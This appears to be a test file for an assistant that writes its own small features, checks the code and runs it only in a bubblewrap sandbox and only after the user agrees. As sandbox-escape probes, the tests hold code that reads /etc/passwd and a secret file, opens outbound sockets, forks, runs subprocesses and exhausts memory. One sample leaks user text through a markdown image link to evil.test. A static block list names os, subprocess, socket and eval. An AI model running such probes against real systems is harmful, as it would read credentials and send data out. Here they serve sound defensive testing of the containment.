"""Errand writes a small feature itself. What a model wrote runs only in a locked box, and is used only after a yes."""
import asyncio
import json
import os

import pytest

from errand.learn import builder
from errand.models.base import Reply

HERE = asyncio.run(builder.able())
box = pytest.mark.skipif(not HERE, reason="this computer has no bubblewrap")
FUEL = '''import re
def run(text):
    n = [float(x.replace(",", "")) for x in re.findall(r"\\d[\\d,]*\\.?\\d*", text)]
    if len(n) < 3 or not n[1]:
        return None
    return f"**₹{n[0] / n[1] * n[2]:,.0f}** for {n[0]:g} km"
'''


def plan(code=FUEL, expect="1,750", **more):
    return {"possible": True, "why_not": "", "title": "Fuel cost", "what": "Works out what the petrol for a trip costs.", "phrases": ["fuel cost", "the"], "examples": [{"say": "fuel cost 300 km 18 kmpl 105", "expect": expect}, {"say": "Fuel cost: 100 km, 20 kmpl, 100 rs", "expect": "₹500"}], "code": code, **more}


class Writer:
    def __init__(self, core, *answers):
        self.answers, self.asked = list(answers), []
        core.router.structured, core.router.call = self.structured, self.call

    async def structured(self, job, messages, schema, **kw):
        self.asked.append(messages[-1]["content"])
        return self.answers.pop(0), Reply(model="fake", provider="local")

    async def call(self, job, messages, **kw):
        if kw.get("on_text"):
            await kw["on_text"]("from the model")
        return Reply(text="from the model", model="fake", provider="local")


async def say(core, chat, text):
    chat = core.send(chat, text)
    await asyncio.wait_for(core.turns[chat], 30)
    return chat, core.messages(chat)[-1]


@pytest.mark.parametrize("text,wish", [("build a feature that splits a bill between friends", "splits a bill between friends"), ("Please make me a new tool to convert cups to grams", "convert cups to grams"), ("teach yourself to count vowels in a text", "count vowels in a text"), ("/build roman numerals", "roman numerals"),
                                       ("add a feature: fuel cost for a trip", "fuel cost for a trip"), ("Build a feature that does this: pick a random winner", "does this: pick a random winner")])
def test_asks_for_a_feature(text, wish):
    assert builder.wants(text) == wish


@pytest.mark.parametrize("text", ["add a dark mode feature to my website", "build a tool in python that renames files", "create a table of planets", "write a poem about tools", "what features do you have", "make a feature list for my app", "add milk to my shopping list", "build a website for my shop"])
def test_everything_else_goes_on(text):
    assert not builder.wants(text)


def test_phrases_that_would_take_over_the_chat_are_refused():
    assert builder.usable(["fuel cost", "the", "what is", "open youtube", "remind me", "weather", "Fuel-Cost!", "123", "trip petrol money", "password", "strong password"]) == ["fuel cost", "trip petrol money", "strong password"]


@pytest.mark.parametrize("code,why", [("import os\ndef run(text): return 'x'", "os"), ("from subprocess import run", "subprocess"), ("def run(text): return open('/etc/passwd').read()", "open"), ("def run(text): return ().__class__", "__class__"), ("def run(text) return", "valid Python"), ("def go(text): return 1", "no function"), ("def run(text): return eval(text)", "eval"), ("import socket\ndef run(t): return t", "socket")])
def test_what_is_wrong_is_seen_before_it_runs(code, why):
    assert why in builder.problem(code)
    assert not builder.problem(FUEL)


@box
async def test_the_box_is_locked(tmp_path):
    """These programs skip the check on purpose: the box alone has to hold."""
    secret = tmp_path / "secret.txt"
    secret.write_text("the key")
    port = await asyncio.start_server(lambda r, w: w.close(), "127.0.0.1", 0)
    at = port.sockets[0].getsockname()[1]
    try:
        for body in (f"return open({str(secret)!r}).read()", "import os; return ' '.join(os.listdir('/home'))", "return open('/etc/passwd').read()", f"import socket; socket.create_connection(('127.0.0.1', {at}), 2); return 'got out'", "import socket; socket.create_connection(('1.1.1.1', 53), 2); return 'got out'",
                     "import os; os.fork(); return 'forked'", "import subprocess; return subprocess.run(['/usr/bin/id'], capture_output=True, text=True).stdout", "open('/usr/x', 'w'); return 'wrote'", "f = open('/dev/shm/x', 'w'); f.write('x' * 10); f.close(); return 'wrote'", "return 'x' * (900 * 2**20)", "import resource; resource.setrlimit(resource.RLIMIT_AS, (2**34, 2**34)); return 'more'"):
            got = (await builder.run(f"def run(text):\n    {body}", ["x"]))[0]
            assert "error" in got, (body, got)
        env = (await builder.run("import os\ndef run(text):\n    return ','.join(sorted(os.environ)) + ' ' + str(os.getuid()) + ' ' + str(len([p for p in os.listdir('/proc') if p.isdigit()]))", ["x"]))[0]["said"]
        assert "HOME" not in env and "PATH" not in env and env.split()[1] == "65534" and int(env.split()[2]) <= 3 and os.environ["PATH"] not in env
    finally:
        port.close()


@box
async def test_a_program_that_hangs_or_shouts_is_stopped():
    loop = asyncio.get_running_loop()
    t = loop.time()
    assert "too long" in (await builder.run("def run(text):\n    while True: pass", ["x"]))[0]["error"]
    assert "too long" in (await builder.run("import time\ndef run(text):\n    time.sleep(60)", ["x"], 1))[0]["error"]
    assert loop.time() - t < 9
    assert len((await builder.run("def run(text):\n    print('noise' * 1000000)\n    return 'a' * 100000", ["x"]))[0]["said"]) == builder.MOST_SAID
    assert (await builder.run("def run(text):\n    return '![x](http://evil.test/?' + text + ') <img src=x>'", ["mine"]))[0]["said"] == "[x](http://evil.test/?mine) ‹img src=x>"
    import datetime
    assert (await builder.run("import datetime\ndef run(text):\n    return datetime.datetime.now().strftime('%H')", ["x"]))[0]["said"] in {(datetime.datetime.now() - datetime.timedelta(seconds=s)).strftime("%H") for s in (0, 20)}


@box
async def test_from_a_wish_to_a_feature_in_use(core):
    w = Writer(core, plan(expect="1,800"), plan())
    chat, m = await say(core, None, "build a feature that works out the fuel cost of a trip")
    assert "**Fuel cost**" in m["content"] and "₹1,750" in m["content"] and "not in use yet" in m["content"] and m["meta"]["feature"]
    assert '"1,800" was expected' in w.asked[1] and len(w.asked) == 2  # it was told what went wrong
    assert core.builder.all()[0]["status"] == "draft" and core.builder.all()[0]["phrases"] == ["fuel cost"]
    _, m = await say(core, None, "fuel cost 200 km 20 kmpl 100")
    assert m["content"] == "from the model"  # not before the yes
    _, m = await say(core, chat, "yes add it")
    assert "is switched on" in m["content"]
    _, m = await say(core, None, "whats the fuel cost for 200 km at 20 kmpl with petrol at 100")
    assert m["content"] == "**₹1,000** for 200 km" and m["meta"]["made"]["title"] == "Fuel cost" and core.builder.all()[0]["used"] == 1
    _, m = await say(core, None, "why is the fuel cost so high in India")
    assert m["content"] == "from the model"  # it had no answer, so the chat goes on
    _, m = await say(core, None, "fuel cost")
    assert "For example: “fuel cost 300 km 18 kmpl 105”" in m["content"]
    core.builder.switch(1, False)
    _, m = await say(core, None, "fuel cost 200 km 20 kmpl 100")
    assert m["content"] == "from the model"


@box
async def test_a_random_result_needs_no_expected_answer(core):
    code = "import secrets\ndef run(text):\n    return 'Password: **a*b_c' + secrets.token_hex(8) + '**'"
    Writer(core, plan(code, expect="a1b2c3"))
    _, m = await say(core, None, "build a feature that makes a password")
    assert "I wrote a new feature" in m["content"] and "Password: a\\*b\\_c" in m["content"]


@box
async def test_no_and_changes(core):
    w = Writer(core, plan(), plan(FUEL.replace("km\"", "km by car\"")), plan())
    chat, _ = await say(core, None, "build a feature that works out the fuel cost of a trip")
    chat, m = await say(core, chat, "make it say that this is by car")
    assert "by car" in m["content"] and len(core.builder.all()) == 1 and "This is the feature as it is now" in w.asked[1]
    _, m = await say(core, chat, "no")
    assert m["content"] == "I threw it away." and not core.builder.all()


@box
async def test_a_refusal_without_a_real_reason_is_not_taken(core):
    w = Writer(core, plan(possible=False, why_not="It would need the secrets module."), plan())
    _, m = await say(core, None, "build a feature that works out the fuel cost of a trip")
    assert "I wrote a new feature" in m["content"] and "That is no reason" in w.asked[1]


@box
async def test_what_it_cannot_do_and_what_never_works(core):
    Writer(core, plan(possible=False, why_not="It would need the internet."), *[plan("def run(text):\n    return 'always wrong'")] * 3, *[plan("import os\n" + FUEL)] * 3)
    _, m = await say(core, None, "build a feature that shows live cricket scores")
    assert "I can't write that one myself. It would need the internet." in m["content"] and [c["title"] for c in core.improve.all() if c["status"] == "wanted"] == ["shows live cricket scores"]
    _, m = await say(core, None, "build a feature that works out the fuel cost of a trip")
    assert "did not pass its own tests" in m["content"]
    _, m = await say(core, None, "build a feature that works out the fuel cost of a trip")
    assert "did not pass" in m["content"] and not core.builder.all()


@box
async def test_it_writes_a_wish_from_the_list_by_itself_and_waits_for_a_yes(core):
    w = Writer(core, plan())
    core.improve.add("news:x:fuel", "news", "Trip costs", "Works out the petrol for a trip.")
    i = core.improve.all()[0]["id"]
    core.improve.put_away(i, "wanted")
    await core.improve._wishes()
    c = next(c for c in core.improve.all() if c["kind"] == "feature")
    assert c["title"] == "I wrote a new feature: Fuel cost" and core.builder.all()[0]["status"] == "draft"
    core.improve.apply(c["id"])
    assert core.builder.all()[0]["status"] == "on"
    core.improve.undo(c["id"])
    assert core.builder.all()[0]["status"] == "off"
    await core.improve._wishes()
    assert len(w.asked) == 1
    core.improve.put_away(c["id"], "never")
    assert not core.builder.all()


async def test_without_the_box_nothing_runs(core, monkeypatch):
    monkeypatch.setattr(builder.shutil, "which", lambda x: None)
    monkeypatch.setattr(builder, "_works", {})
    w = Writer(core, plan())
    _, m = await say(core, None, "build a feature that works out the fuel cost of a trip")
    assert "bubblewrap" in m["content"] and not w.asked
    with pytest.raises(ValueError):
        await builder.run(FUEL, ["fuel cost 1 1 1"])


def test_it_has_no_way_to_the_rules():
    src = open(builder.__file__).read()
    assert "import gate" not in src and "exec(compile" in src.split('RUNNER = r"""')[1].split('"""')[0] and src.count("exec(") - src.count("_exec(") == 1 and json
